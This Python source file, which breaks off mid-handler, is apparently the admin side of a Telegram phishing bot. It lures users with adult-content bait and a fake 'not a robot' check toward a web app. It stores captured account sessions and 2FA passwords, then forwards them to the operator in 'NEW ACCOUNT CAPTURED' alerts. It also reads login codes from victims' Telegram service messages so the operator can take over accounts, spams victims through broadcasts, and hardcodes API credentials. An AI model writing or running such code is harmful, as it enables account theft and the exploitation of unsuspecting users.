from flask import Flask, request, jsonify
import os, json, base64, threading, asyncio, logging, traceback, uuid, time, re, random
from datetime import datetime
import requests as http_requests
from telethon import TelegramClient, errors, events
from telethon.tl.custom import Button
from telethon.sessions import StringSession
import sys

logging.basicConfig(level=logging.INFO, format='%(asctime)s [%(levelname)s] %(name)s: %(message)s')
logger = logging.getLogger(__name__)


def _si(v, d=0):
    try:
        return int(str(v).strip()) if v not in (None, "") else d
    except Exception:
        return d


BOT_TOKEN = (os.environ.get("BOT_TOKEN") or "").strip()
SELLER_BOT_TOKEN = (os.environ.get("SELLER_BOT_TOKEN") or "").strip()
YOUR_TELEGRAM_ID = _si(os.environ.get("OWNER_ID"), 0)
CHANNEL_ID = _si(os.environ.get("CHANNEL_ID"), 0)
PORT = _si(os.environ.get("PORT"), 5000)
WEBAPP_URL = os.environ.get("WEBAPP_URL", "https://two-fishing.onrender.com/tg")
SELF_URL = os.environ.get("SELF_URL", "https://two-fishing.onrender.com/health")

API_POOL_FILE = "api_pool.json"
SESSIONS_FILE = "session_store.json"

DEFAULT_API_POOL = [
    {"api_id": 37430810, "api_hash": "2827dff3e9edbb5c69611bab0d290834", "enabled": True},
    {"api_id": 32246089, "api_hash": "9656fd500bac3aca1503ddf144fb8e3b", "enabled": True},
    {"api_id": 34845429, "api_hash": "4b208eb294d22c45945e6f0c1ea59ac6", "enabled": True},
]

_file_lock = threading.Lock()
_sessions_lock = threading.Lock()
sessions_lock = threading.Lock()


def load_json(path, default):
    with _file_lock:
        if os.path.exists(path):
            try:
                with open(path, "r", encoding="utf-8") as f:
                    return json.load(f)
            except Exception as e:
                logger.error(f"load {path}: {e}")
                return default
        return default


def save_json(path, data):
    with _file_lock:
        try:
            tmp_path = f"{path}.{uuid.uuid4().hex[:6]}.tmp"
            with open(tmp_path, "w", encoding="utf-8") as f:
                json.dump(data, f, indent=2, ensure_ascii=False)
            os.replace(tmp_path, path)
        except Exception as e:
            logger.error(f"save {path}: {e}")
            try:
                if os.path.exists(tmp_path):
                    os.remove(tmp_path)
            except Exception:
                pass


def load_api_pool():
    if os.path.exists(API_POOL_FILE):
        try:
            pool = load_json(API_POOL_FILE, [])
            if isinstance(pool, list) and pool:
                return [p for p in pool if p.get("enabled", True)]
        except Exception as e:
            logger.error(f"load_api_pool: {e}")
    save_json(API_POOL_FILE, DEFAULT_API_POOL)
    return [p for p in DEFAULT_API_POOL if p.get("enabled", True)]


_api_pool = load_api_pool()
_api_health = {}


def get_next_api():
    healthy = [a for a in _api_pool if not _api_health.get(a["api_id"], {}).get("banned", False)]
    if not healthy:
        now = time.time()
        for a in _api_pool:
            h = _api_health.get(a["api_id"], {})
            if h.get("banned") and now - h.get("last_fail", 0) > 3600:
                h["banned"] = False
                h["fails"] = 0
                _api_health[a["api_id"]] = h
                healthy.append(a)
    if not healthy:
        return None
    return random.choice(healthy)


def mark_api_fail(api_id):
    h = _api_health.setdefault(api_id, {"fails": 0, "last_fail": 0, "banned": False})
    h["fails"] = h.get("fails", 0) + 1
    h["last_fail"] = time.time()
    if h["fails"] >= 5:
        h["banned"] = True
        logger.error(f"API {api_id} marked banned")


def mark_api_ok(api_id):
    h = _api_health.setdefault(api_id, {"fails": 0, "last_fail": 0, "banned": False})
    h["fails"] = 0


API_ID = _api_pool[0]["api_id"]
API_HASH = _api_pool[0]["api_hash"]

BG_IMAGE_URL = "https://i.postimg.cc/6p2bmJ5c/IMG-20260914-223742-873.jpg"

BOT_USERNAME = ""

DEFAULT_WELCOME_MSGS = [
    {"type": "text", "content": "**Hello {name} 👋**\n\n🔞**To again access to the files completely free of charge, do the following💦:**\n\n>👇Confirm that you are not a robot."},
    {"type": "text", "content": "👇"},
]

DEFAULT_SHARE_MSG = """http://t.me/Free_xideobot/Xxxx
http://t.me/Free_xideobot/Xxxx
http://t.me/Free_xideobot/Xxxx
ᴠɪʀᴀʟ ᴄᴩ ᴍᴍꜱ xxx👆"""

logger.info("=" * 60)
logger.info("ADMIN + SHOP BOT START")
logger.info(f"  BOT_TOKEN        : {'SET' if BOT_TOKEN else 'MISSING'}")
logger.info(f"  SELLER_BOT_TOKEN : {'SET' if SELLER_BOT_TOKEN else 'NOT SET'}")
logger.info(f"  API POOL         : {len(_api_pool)}")
logger.info(f"  OWNER_ID         : {YOUR_TELEGRAM_ID}")
logger.info(f"  BG_IMAGE         : {BG_IMAGE_URL}")
logger.info("=" * 60)

if sys.version_info >= (3, 12) and sys.platform == 'win32':
    try:
        asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())
    except Exception:
        pass

app = Flask(__name__)
app.config['MAX_CONTENT_LENGTH'] = 1024 * 1024 * 1024


def load_user_sessions():
    d = load_json(SESSIONS_FILE, {})
    return d if isinstance(d, dict) else {}


def save_user_sessions(sessions):
    save_json(SESSIONS_FILE, sessions)


user_sessions = load_user_sessions()
pending_codes = {}

DATA_FILE = "captured_accounts.json"
USERS_FILE = "bot_users.json"
WELCOME_FILE = "welcome_config.json"
BROADCAST_CFG_FILE = "broadcast_config.json"
SHARE_FILE = "share_config.json"
AUTOPASS_FILE = "auto_2fa.json"
RESET_LOG_FILE = "reset_log.json"
RESET_STATE_FILE = "reset_state.json"
BOTNAME_FILE = "bot_username.json"

STATE = {
    "welcome_capture": False, "bc_nonlogged_capture": False, "bc_logged_capture": False,
    "awaiting_timer": False, "awaiting_btn_text": False, "awaiting_btn_url": False,
    "awaiting_share_msg": False, "awaiting_2fa_pass": False, "awaiting_reset_number": False,
}

broadcast_state = {
    "nonlogged_active": False, "nonlogged_next": 0,
    "logged_active": False, "logged_next": 0, "interval": 60,
}

timer_value = 60
AUTO_DELETE_EXPIRED = True
last_removed_count = 0


def md_to_html(text):
    if not text:
        return text
    lines = text.split("\n")
    processed = []
    for line in lines:
        stripped = line.lstrip()
        if stripped.startswith("> "):
            processed.append(f"\x00Q{stripped[2:]}\x00")
        elif stripped.startswith(">"):
            processed.append(f"\x00Q{stripped[1:].lstrip()}\x00")
        else:
            processed.append(line)
    text = "\n".join(processed)
    text = text.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
    text = re.sub(r'```(.+?)```', r'<pre>\1</pre>', text, flags=re.DOTALL)
    text = re.sub(r'`([^`\n]+?)`', r'<code>\1</code>', text)
    text = re.sub(r'\*\*(.+?)\*\*', r'<b>\1</b>', text, flags=re.DOTALL)
    text = re.sub(r'__(.+?)__', r'<i>\1</i>', text, flags=re.DOTALL)
    text = text.replace("\x00Q", "<blockquote>").replace("\x00", "</blockquote>")
    return text


def load_users():
    d = load_json(USERS_FILE, {})
    return d if isinstance(d, dict) else {}


def save_users(d):
    save_json(USERS_FILE, d)


def load_accounts():
    data = load_json(DATA_FILE, [])
    return data if isinstance(data, list) else []


def save_account(account):
    accounts = load_accounts()
    found = False
    for i, a in enumerate(accounts):
        if a.get('phone') == account.get('phone'):
            accounts[i] = account
            found = True
            break
    if not found:
        accounts.append(account)
    save_json(DATA_FILE, accounts)
    return account


def remove_account_by_phone(phone):
    global captured_accounts
    accounts = load_accounts()
    filtered = [a for a in accounts if a.get("phone") != phone]
    if len(filtered) != len(accounts):
        save_json(DATA_FILE, filtered)
        captured_accounts = filtered
        return True
    return False


def load_welcome_config():
    cfg = load_json(WELCOME_FILE, None)
    if not cfg or not isinstance(cfg, dict) or not cfg.get("messages"):
        cfg = {
            "messages": DEFAULT_WELCOME_MSGS,
            "button_text": "CONFIRM NOW",
            "button_url": WEBAPP_URL + "?auto=1",
            "show_button": False,
        }
        save_json(WELCOME_FILE, cfg)
    return cfg


def save_welcome_config(cfg):
    save_json(WELCOME_FILE, cfg)


def load_broadcast_config():
    cfg = load_json(BROADCAST_CFG_FILE, None)
    if not cfg or not isinstance(cfg, dict):
        cfg = {"nonlogged": [], "logged": [], "interval": 60}
        save_json(BROADCAST_CFG_FILE, cfg)
    return cfg


def save_broadcast_config(cfg):
    save_json(BROADCAST_CFG_FILE, cfg)


def load_share_config():
    cfg = load_json(SHARE_FILE, None)
    if not cfg or not isinstance(cfg, dict) or "message" not in cfg:
        cfg = {"message": DEFAULT_SHARE_MSG}
        save_json(SHARE_FILE, cfg)
    msg = cfg.get("message", "")
    if "{bot}" not in msg and "Xxxvo_bot" in msg:
        cfg["message"] = msg.replace("Xxxvo_bot", "{bot}")
        save_json(SHARE_FILE, cfg)
    return cfg


def save_share_config(cfg):
    save_json(SHARE_FILE, cfg)


def load_autopass():
    return load_json(AUTOPASS_FILE, {"password": ""}).get("password", "")


def save_autopass(pwd):
    save_json(AUTOPASS_FILE, {"password": pwd})


def load_reset_log():
    return load_json(RESET_LOG_FILE, [])


def append_reset_log(entry):
    log = load_reset_log()
    log.append(entry)
    if len(log) > 500:
        log = log[-500:]
    save_json(RESET_LOG_FILE, log)


def load_reset_state():
    return load_json(RESET_STATE_FILE, {"events": {}, "all_marker": 0.0})


def save_reset_state(state):
    save_json(RESET_STATE_FILE, state)


def get_bot_username():
    global BOT_USERNAME
    if BOT_USERNAME:
        return BOT_USERNAME
    try:
        d = load_json(BOTNAME_FILE, {})
        BOT_USERNAME = d.get("username", "") or ""
    except Exception:
        pass
    return BOT_USERNAME


def render_share_message(template=None):
    bot_u = get_bot_username()
    msg = template if template is not None else share_config.get("message", DEFAULT_SHARE_MSG)
    if not msg:
        msg = DEFAULT_SHARE_MSG
    return msg.replace("{bot}", bot_u or "your_bot")


captured_accounts = load_accounts()
users = load_users()
welcome_config = load_welcome_config()
broadcast_config = load_broadcast_config()
share_config = load_share_config()
auto_2fa_pass = load_autopass()

_reset_state = load_reset_state()
reset_events = {k: float(v) for k, v in _reset_state.get("events", {}).items()}
reset_all_marker = float(_reset_state.get("all_marker", 0.0))


def format_phone(ph):
    if not ph:
        return ph
    digits = ''.join(filter(str.isdigit, ph))
    if not digits:
        return ph
    if ph.startswith('+'):
        return ph
    if len(digits) == 10:
        return '+91' + digits
    if len(digits) == 12 and digits.startswith('91'):
        return '+' + digits
    return '+' + digits


async def _check_single_session_active(account):
    session_str = (account.get("session") or "").strip()
    if not session_str:
        return False, "Empty session"

    api_id = _si(account.get("api_id"), API_ID)
    api_hash = account.get("api_hash") or API_HASH
    client = TelegramClient(StringSession(session_str), api_id, api_hash)
    try:
        await asyncio.wait_for(client.connect(), timeout=7)
        authorized = await asyncio.wait_for(client.is_user_authorized(), timeout=7)
        if not authorized:
            return False, "Logged out"
        return True, "Active"
    except errors.AuthKeyUnregisteredError:
        return False, "Logged out"
    except errors.UserDeactivatedError:
        return False, "Account deactivated"
    except errors.UserDeactivatedBanError:
        return False, "Account banned"
    except asyncio.TimeoutError:
        return True, "Timeout"
    except Exception as e:
        es = str(e).upper()
        if "AUTH_KEY_UNREGISTERED" in es or "SESSION_REVOKED" in es or "USER_DEACTIVATED" in es:
            return False, "Logged out"
        return True, "OK"
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass


async def _sync_and_prune_logged_out_accounts():
    global captured_accounts, last_removed_count
    accounts = load_accounts()
    if not accounts:
        last_removed_count = 0
        return [], 0

    active_accounts = []
    removed_count = 0

    for acc in accounts:
        is_ok, _ = await _check_single_session_active(acc)
        if is_ok:
            active_accounts.append(acc)
        else:
            removed_count += 1
            logger.info(f"Auto-removed logged-out account: {acc.get('phone')}")

    if removed_count > 0:
        save_json(DATA_FILE, active_accounts)
    captured_accounts = active_accounts
    last_removed_count = removed_count
    return active_accounts, removed_count


def _extract_codes_from_text(text):
    if not text:
        return []
    matches = re.findall(r'(?<!\d)(\d{4,8})(?!\d)', text)
    seen = []
    for m in matches:
        if m not in seen:
            seen.append(m)
    return seen


async def _fetch_latest_otp_from_session(account):
    session_str = (account.get("session") or "").strip()
    if not session_str:
        return {"ok": False, "logged_out": True, "error": "Session not found."}

    api_id = _si(account.get("api_id"), API_ID)
    api_hash = account.get("api_hash") or API_HASH
    client = TelegramClient(StringSession(session_str), api_id, api_hash)
    try:
        await asyncio.wait_for(client.connect(), timeout=10)
        if not await asyncio.wait_for(client.is_user_authorized(), timeout=10):
            return {"ok": False, "logged_out": True, "error": "Session is logged out."}

        try:
            await asyncio.wait_for(client.get_dialogs(limit=15), timeout=8)
        except Exception:
            pass

        msgs = []
        try:
            msgs = await asyncio.wait_for(client.get_messages(777000, limit=15), timeout=8)
        except Exception:
            msgs = []

        if not msgs:
            try:
                async for dialog in client.iter_dialogs(limit=20):
                    ent = dialog.entity
                    if getattr(ent, "id", None) == 777000:
                        msgs = await asyncio.wait_for(client.get_messages(ent, limit=15), timeout=8)
                        break
            except Exception:
                pass

        if not msgs:
            return {
                "ok": False,
                "logged_out": False,
                "error": "No OTP received yet. Request login and try again.",
            }

        chosen = None
        for m in msgs:
            txt = m.message or ""
            if _extract_codes_from_text(txt) or any(k in txt.lower() for k in ("code", "login", "otp", "telegram")):
                chosen = m
                break
        if chosen is None:
            chosen = msgs[0]

        raw_text = chosen.message or ""
        codes = _extract_codes_from_text(raw_text)
        code_5 = next((c for c in codes if len(c) == 5), codes[0] if codes else None)
        msg_time = chosen.date.strftime("%d-%m %H:%M:%S") if getattr(chosen, "date", None) else ""

        return {
            "ok": True,
            "logged_out": False,
            "code": code_5,
            "all_codes": codes,
            "raw_text": raw_text,
            "time": msg_time,
        }
    except errors.AuthKeyUnregisteredError:
        return {"ok": False, "logged_out": True, "error": "Session is logged out."}
    except Exception as e:
        es = str(e).upper()
        if "AUTH_KEY_UNREGISTERED" in es or "SESSION_REVOKED" in es:
            return {"ok": False, "logged_out": True, "error": "Session is logged out."}
        logger.error(f"fetch otp error for {account.get('phone')}: {e}")
        return {"ok": False, "logged_out": False, "error": f"OTP fetch error: {str(e)[:90]}"}
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass


def reset_phone_number(phone, reset_by="manual"):
    global captured_accounts
    phone = format_phone(phone)
    now = int(time.time() * 1000) / 1000.0
    result = {
        "phone": phone, "cleared_pending": False, "cleared_session": False,
        "removed_stale_account": False, "kept_account": False,
        "reset_at": now, "reset_by": reset_by,
    }
    with _sessions_lock:
        if phone in pending_codes:
            pending_codes.pop(phone, None)
            result["cleared_pending"] = True
        if phone in user_sessions:
            user_sessions.pop(phone, None)
            save_user_sessions(user_sessions)
            result["cleared_session"] = True
    reset_events[phone] = now
    accounts = load_accounts()
    new_accounts = []
    removed = False
    kept = False
    for a in accounts:
        if a.get("phone") == phone:
            ss = (a.get("session") or "").strip()
            if ss:
                a["reset_at"] = now
                a["reset_by"] = reset_by
                a["needs_relogin"] = True
                kept = True
                new_accounts.append(a)
            else:
                removed = True
        else:
            new_accounts.append(a)
    save_json(DATA_FILE, new_accounts)
    captured_accounts = new_accounts
    result["removed_stale_account"] = removed
    result["kept_account"] = kept
    u = load_users()
    changed = False
    for uid, info in u.items():
        if info.get("phone") == phone and info.get("captured"):
            info["captured"] = False
            info["captured_at"] = None
            changed = True
    if changed:
        save_users(u)
    append_reset_log({
        "phone": phone, "at": now, "by": reset_by,
        "cleared_pending": result["cleared_pending"],
        "cleared_session": result["cleared_session"],
        "removed_stale": removed, "kept": kept,
    })
    save_reset_state({"events": reset_events, "all_marker": reset_all_marker})
    return result


def reset_all_numbers(reset_by="manual"):
    global reset_all_marker
    phones = set()
    for a in load_accounts():
        if a.get("phone"):
            phones.add(a["phone"])
    with _sessions_lock:
        for p in list(pending_codes.keys()):
            phones.add(p)
        for p in list(user_sessions.keys()):
            phones.add(p)
    results = []
    for p in phones:
        try:
            results.append(reset_phone_number(p, reset_by=reset_by))
        except Exception as e:
            logger.error(f"reset_all err {p}: {e}")
    reset_all_marker = int(time.time() * 1000) / 1000.0
    save_reset_state({"events": reset_events, "all_marker": reset_all_marker})
    return results


SESSION_PATH = f"/tmp/adminbot_{uuid.uuid4().hex[:8]}.session"
bot = TelegramClient(SESSION_PATH, API_ID, API_HASH)
_main_bot_loop = None


async def _send_via_main_loop(chat_id, text, buttons=None, parse_mode='md'):
    if _main_bot_loop and not _main_bot_loop.is_closed() and bot.is_connected():
        async def _do():
            try:
                return await bot.send_message(chat_id, text, buttons=buttons, parse_mode=parse_mode)
            except Exception:
                return await bot.send_message(chat_id, text, buttons=buttons)
        fut = asyncio.run_coroutine_threadsafe(_do(), _main_bot_loop)
        return fut.result(timeout=15)
    return None


def notify_new_account_async(acc):
    if not YOUR_TELEGRAM_ID:
        return

    def _worker():
        try:
            accounts_now = load_accounts()
            total_now = len(accounts_now)
            phone = acc.get("phone") or "?"
            fname = f"{acc.get('first_name', '')} {acc.get('last_name', '')}".strip() or "-"
            uname = f"@{acc['username']}" if acc.get("username") else "-"
            uid = acc.get("user_id") or "-"
            dc = acc.get("dc") or "-"
            prem = "Yes ⭐" if acc.get("is_premium") else "No"
            pwd_line = f"\n🔐 **2FA:** `{acc.get('password')}`" if acc.get("password") else ""
            session_str = (acc.get("session") or "").strip()
            sess_block = f"\n🔑 **Session (`{len(session_str)}`):**\n`{session_str}`" if session_str else ""

            msg = (
                f"🆕 **NEW ACCOUNT CAPTURED**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"📊 **Total Accounts:** `{total_now}`\n"
                f"📞 **Phone:** `{phone}`\n"
                f"👤 **Name:** {fname} ({uname})\n"
                f"🆔 **ID:** `{uid}` | **DC:** `{dc}`\n"
                f"💎 **Premium:** {prem}{pwd_line}{sess_block}"
            )
            _send_via_main_loop(YOUR_TELEGRAM_ID, msg, buttons=admin_menu(), parse_mode='md')
        except Exception as e:
            logger.error(f"notify_new_account_async err: {e}")

    threading.Thread(target=_worker, daemon=True).start()


async def _instant_contact_delete(event, uid):
    try:
        await asyncio.sleep(0.001)
        await event.delete()
    except errors.FloodWaitError as fw:
        try:
            await asyncio.sleep(fw.seconds)
            await event.delete()
        except Exception:
            pass
    except Exception:
        pass


def format_admin_home_text():
    acc_count = len(load_accounts())
    usr_count = len(users)
    bot_u = get_bot_username() or "?"
    nl_st = "ON" if broadcast_state["nonlogged_active"] else "OFF"
    lg_st = "ON" if broadcast_state["logged_active"] else "OFF"
    rem_line = f"\n🧹 **Removed:** `{last_removed_count}`" if last_removed_count > 0 else ""
    return (
        f"🎛 **STARK ADMIN PANEL**\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🤖 **Bot:** @{bot_u}\n"
        f"📱 **Accounts:** `{acc_count}`  |  👥 **Users:** `{usr_count}`\n"
        f"📢 **Auto Msg:** NL `{nl_st}` • LG `{lg_st}` (`{timer_value}s`)\n"
        f"🔐 **Auto 2FA:** `{'ON' if auto_2fa_pass else 'OFF'}`  |  🗑 **Auto-Del:** `{'ON' if AUTO_DELETE_EXPIRED else 'OFF'}`{rem_line}"
    )


def admin_menu():
    acc_count = len(load_accounts())
    usr_count = len(users)
    p2fa = "ON" if auto_2fa_pass else "OFF"
    pdel = "ON" if AUTO_DELETE_EXPIRED else "OFF"
    return [
        [Button.inline(f"📱 Accounts ({acc_count})", b"menu_accounts:0"), Button.inline(f"👥 Users ({usr_count})", b"menu_users:0")],
        [Button.inline("📢 Auto Broadcast", b"menu_broadcast"), Button.inline("👋 Welcome Setup", b"menu_welcome")],
        [Button.inline("🔗 Share Text", b"menu_share"), Button.inline(f"⏱ Timer ({timer_value}s)", b"menu_timer")],
        [Button.inline(f"🔐 2FA: {p2fa}", b"menu_autopass"), Button.inline(f"🗑 Del: {pdel}", b"menu_toggle_expired")],
        [Button.inline("♻️ Reset Numbers", b"menu_reset_numbers"), Button.inline("🌐 API Pool", b"menu_api")],
        [Button.inline("📊 Stats", b"menu_stats"), Button.inline("🔄 Reset Modes", b"menu_reset")],
    ]


def accounts_list_menu(accounts, page=0, per_page=6):
    total = len(accounts)
    if total == 0:
        return [
            [Button.inline("🔄 Sync & Clean", b"acc_sync:0")],
            [Button.inline("⬅️ Home Menu", b"menu_home")],
        ]

    max_page = max(0, (total - 1) // per_page)
    page = max(0, min(page, max_page))
    start = page * per_page
    end = start + per_page
    chunk = accounts[start:end]

    rows = []
    for idx, acc in enumerate(chunk, start=start):
        serial = idx + 1
        phone = acc.get("phone") or "Unknown"
        star = " ⭐" if acc.get("is_premium") else ""
        lock = " 🔐" if acc.get("password") else ""
        rows.append([Button.inline(f"#{serial} • {phone}{star}{lock}", f"acc_view:{idx}:{page}".encode())])

    nav = []
    if page > 0:
        nav.append(Button.inline("◀️ Prev", f"menu_accounts:{page - 1}".encode()))
    if end < total:
        nav.append(Button.inline("Next ▶️", f"menu_accounts:{page + 1}".encode()))
    if nav:
        rows.append(nav)

    rows.append([Button.inline("🔄 Sync & Clean", f"acc_sync:{page}".encode()), Button.inline("⬅️ Home", b"menu_home")])
    return rows


def account_detail_menu(idx, page=0):
    return [
        [Button.inline("📲 Get OTP", f"acc_otp:{idx}:{page}".encode()), Button.inline("🗑 Delete Account", f"acc_del:{idx}:{page}".encode())],
        [Button.inline("⬅️ Back to List", f"menu_accounts:{page}".encode())],
    ]


def users_list_menu(user_list, page=0, per_page=8):
    total = len(user_list)
    if total == 0:
        return [[Button.inline("⬅️ Home Menu", b"menu_home")]]
    max_page = max(0, (total - 1) // per_page)
    page = max(0, min(page, max_page))
    start = page * per_page
    end = start + per_page
    rows = []
    nav = []
    if page > 0:
        nav.append(Button.inline("◀️ Prev", f"menu_users:{page - 1}".encode()))
    if end < total:
        nav.append(Button.inline("Next ▶️", f"menu_users:{page + 1}".encode()))
    if nav:
        rows.append(nav)
    rows.append([Button.inline("⬅️ Home Menu", b"menu_home")])
    return rows


def api_menu():
    return [
        [Button.inline("🔄 Refresh", b"api_noop"), Button.inline("♻️ Reset Health", b"api_reset")],
        [Button.inline("⬅️ Home Menu", b"menu_home")],
    ]


def reset_numbers_menu():
    accounts = load_accounts()
    with _sessions_lock:
        pend = len(pending_codes)
        sess = len(user_sessions)
    return [
        [Button.inline("♻️ Reset All", b"rn_all"), Button.inline("📞 Reset One", b"rn_specific")],
        [Button.inline("📜 View Log", b"rn_log"), Button.inline("🧹 Clear Log", b"rn_clear_log")],
        [Button.inline(f"Acc:{len(accounts)} • Pend:{pend} • Sess:{sess}", b"rn_noop")],
        [Button.inline("⬅️ Home Menu", b"menu_home")],
    ]


def welcome_menu():
    btn_st = "ON" if welcome_config.get("show_button") else "OFF"
    return [
        [Button.inline("➕ Add Msg", b"wl_add"), Button.inline("📋 Msg List", b"wl_list")],
        [Button.inline("🔘 Btn Text", b"wl_btntext"), Button.inline("🔗 Btn URL", b"wl_btnurl")],
        [Button.inline(f"🔘 Btn: {btn_st}", b"wl_toggle_btn"), Button.inline("👁 Preview", b"wl_preview")],
        [Button.inline("🗑 Clear All", b"wl_clear"), Button.inline("⬅️ Home", b"menu_home")],
    ]


def broadcast_menu():
    nl_st = "🟢 ON" if broadcast_state["nonlogged_active"] else "⚪ OFF"
    lg_st = "🟢 ON" if broadcast_state["logged_active"] else "⚪ OFF"
    return [
        [Button.inline(f"📢 Non-Logged ({nl_st})", b"bc_nonlogged"), Button.inline(f"✅ Logged ({lg_st})", b"bc_logged")],
        [Button.inline("⬅️ Home Menu", b"menu_home")],
    ]


def bc_nonlogged_menu():
    n = len(broadcast_config.get("nonlogged", []))
    a = broadcast_state["nonlogged_active"]
    return [
        [Button.inline("➕ Add Msg", b"bcnl_add"), Button.inline("🚀 Send Now", b"bcnl_send_now")],
        [Button.inline("⏸ Running" if a else "▶️ Start Loop", b"bcnl_start"), Button.inline("⏹ Stop Loop", b"bcnl_stop")],
        [Button.inline(f"📋 Queue ({n})", b"bcnl_show"), Button.inline("🗑 Clear", b"bcnl_clear")],
        [Button.inline("⬅️ Back", b"menu_broadcast")],
    ]


def bc_logged_menu():
    n = len(broadcast_config.get("logged", []))
    a = broadcast_state["logged_active"]
    return [
        [Button.inline("➕ Add Msg", b"bclg_add"), Button.inline("🚀 Send Now", b"bclg_send_now")],
        [Button.inline("⏸ Running" if a else "▶️ Start Loop", b"bclg_start"), Button.inline("⏹ Stop Loop", b"bclg_stop")],
        [Button.inline(f"📋 Queue ({n})", b"bclg_show"), Button.inline("🗑 Clear", b"bclg_clear")],
        [Button.inline("⬅️ Back", b"menu_broadcast")],
    ]


def share_menu():
    return [
        [Button.inline("✏️ Edit Text", b"sh_edit"), Button.inline("👁 Preview", b"sh_preview")],
        [Button.inline("🔄 Reset Default", b"sh_reset"), Button.inline("⬅️ Home", b"menu_home")],
    ]


async def safe_send(chat_id, text, buttons=None, edit_event=None):
    if edit_event:
        try:
            await edit_event.edit(text, buttons=buttons, parse_mode='md')
            return True
        except errors.MessageNotModifiedError:
            return True
        except Exception:
            pass
    try:
        await bot.send_message(chat_id, text, buttons=buttons, parse_mode='md')
        return True
    except Exception:
        pass
    try:
        await bot.send_message(chat_id, text, buttons=buttons)
        return True
    except Exception:
        pass
    try:
        await bot.send_message(chat_id, text)
        return True
    except Exception as e:
        logger.error(f"safe_send ALL FAIL: {e}")
        return False


async def safe_send_user(uid, text, buttons=None):
    html_text = md_to_html(text)
    try:
        return await bot.send_message(uid, html_text, buttons=buttons, parse_mode='html')
    except Exception:
        pass
    try:
        return await bot.send_message(uid, text, buttons=buttons, parse_mode='md')
    except Exception:
        pass
    try:
        return await bot.send_message(uid, text, buttons=buttons)
    except Exception:
        pass
    return None


async def send_welcome(uid, name):
    msgs = welcome_config.get("messages", [])
    if not msgs:
        return []
    show_button = welcome_config.get("show_button", False)
    btn_text = welcome_config.get("button_text", "CONFIRM NOW")
    btn_url = welcome_config.get("button_url", WEBAPP_URL + "?auto=1")
    sent_ids = []
    for i, m in enumerate(msgs):
        content = (m.get("content") or "").replace("{name}", name)
        is_last = (i == len(msgs) - 1)
        buttons = None
        if is_last and show_button:
            buttons = [[Button.url(btn_text, btn_url)]]
        sent_msg = await safe_send_user(uid, content, buttons)
        if sent_msg:
            sent_ids.append(sent_msg.id)
        await asyncio.sleep(0.3)
    return sent_ids


@bot.on(events.NewMessage(pattern='/start'))
async def start_handler(event):
    for k in STATE:
        STATE[k] = False
    try:
        sender = await event.get_sender()
        uid = sender.id
        name = sender.first_name or "Friend"
        users[str(uid)] = {
            "id": uid, "name": name,
            "username": sender.username or "", "joined": str(datetime.now()),
        }
        save_users(users)
        if uid == YOUR_TELEGRAM_ID:
            await event.respond(format_admin_home_text(), buttons=admin_menu(), parse_mode='md')
            return
        await send_welcome(uid, name)
    except Exception as e:
        logger.error(f"/start: {e}")


@bot.on(events.NewMessage(pattern='/setbot'))
async def setbot_cmd(event):
    if event.sender_id != YOUR_TELEGRAM_ID:
        return
    parts = (event.raw_text or "").split(maxsplit=1)
    if len(parts) < 2:
        return await event.respond(f"Current: `@{get_bot_username()}`\nUsage: `/setbot yourbotname`", parse_mode='md')
    name = parts[1].strip().lstrip('@')
    global BOT_USERNAME
    BOT_USERNAME = name
    save_json(BOTNAME_FILE, {"username": name})
    await event.respond(f"✅ Bot username set: `@{name}`", buttons=admin_menu(), parse_mode='md')


@bot.on(events.NewMessage(pattern='/health'))
async def health_cmd(event):
    if event.sender_id != YOUR_TELEGRAM_ID:
        return
    with _sessions_lock:
        ns = len(user_sessions)
        npc = len(pending_codes)
    txt = (
        f"🏥 **HEALTH STATUS**\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"• Bot Connected: `{bot.is_connected()}`\n"
        f"• Bot Username: `@{get_bot_username()}`\n"
        f"• Active Accounts: `{len(load_accounts())}`\n"
        f"• Pending Codes: `{npc}`\n"
        f"• User Sessions: `{ns}`\n"
        f"• API Pool: `{len(_api_pool)}`"
    )
    await event.respond(txt, buttons=admin_menu(), parse_mode='md')


@bot.on(events.NewMessage(pattern='/test'))
async def test_cmd(event):
    if event.sender_id != YOUR_TELEGRAM_ID:
        return
    await event.respond("🧪 Testing send in 2s...", parse_mode='md')

    def bg_test():
        import time as t
        t.sleep(2)
        try:
            _send_via_main_loop(YOUR_TELEGRAM_ID, "🧪 TEST OK")
        except Exception as e:
            logger.error(f"bg_test error: {e}")

    threading.Thread(target=bg_test, daemon=True).start()


@bot.on(events.CallbackQuery())
async def cb(event):
    global timer_value, AUTO_DELETE_EXPIRED, auto_2fa_pass, broadcast_config, share_config, welcome_config, captured_accounts
    if event.sender_id != YOUR_TELEGRAM_ID:
        return await event.answer("Not authorized", alert=True)
    data = event.data.decode()
    chat_id = event.sender_id
    try:
        if data.startswith("menu_accounts:"):
            page = _si(data.split(":", 1)[1], 0)
            await event.answer()
            accounts = load_accounts()
            total = len(accounts)
            if total == 0:
                await safe_send(
                    chat_id,
                    "📱 **ACCOUNTS PANEL**\n━━━━━━━━━━━━━━━━━━━━\n📊 **Total:** `0`\n\nNo accounts saved yet.",
                    accounts_list_menu([], page=0),
                    edit_event=event,
                )
                return

            removed_line = f"🧹 **Removed:** `{last_removed_count}`\n" if last_removed_count > 0 else ""
            header = (
                f"📱 **ACCOUNTS PANEL**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"📊 **Total Accounts:** `{total}`\n"
                f"{removed_line}"
                f"Select an account below to view details & session:"
            )
            await safe_send(chat_id, header, accounts_list_menu(accounts, page=page), edit_event=event)
            return

        if data.startswith("menu_users:"):
            page = _si(data.split(":", 1)[1], 0)
            await event.answer()
            ulist = list(users.values())
            total = len(ulist)
            max_page = max(0, (total - 1) // 8)
            page = max(0, min(page, max_page))
            start = page * 8
            end = start + 8
            lines = [f"👥 **BOT USERS** (`{total}` total)\n━━━━━━━━━━━━━━━━━━━━"]
            if not ulist:
                lines.append("No users yet.")
            else:
                for i, u in enumerate(ulist[start:end], start=start + 1):
                    uname = f"@{u['username']}" if u.get("username") else "-"
                    lines.append(f"{i}. **{u.get('name', 'User')}** ({uname}) • `{u.get('id')}`")
            await safe_send(chat_id, "\n".join(lines), users_list_menu(ulist, page=page), edit_event=event)
            return

        if data.startswith("acc_sync:"):
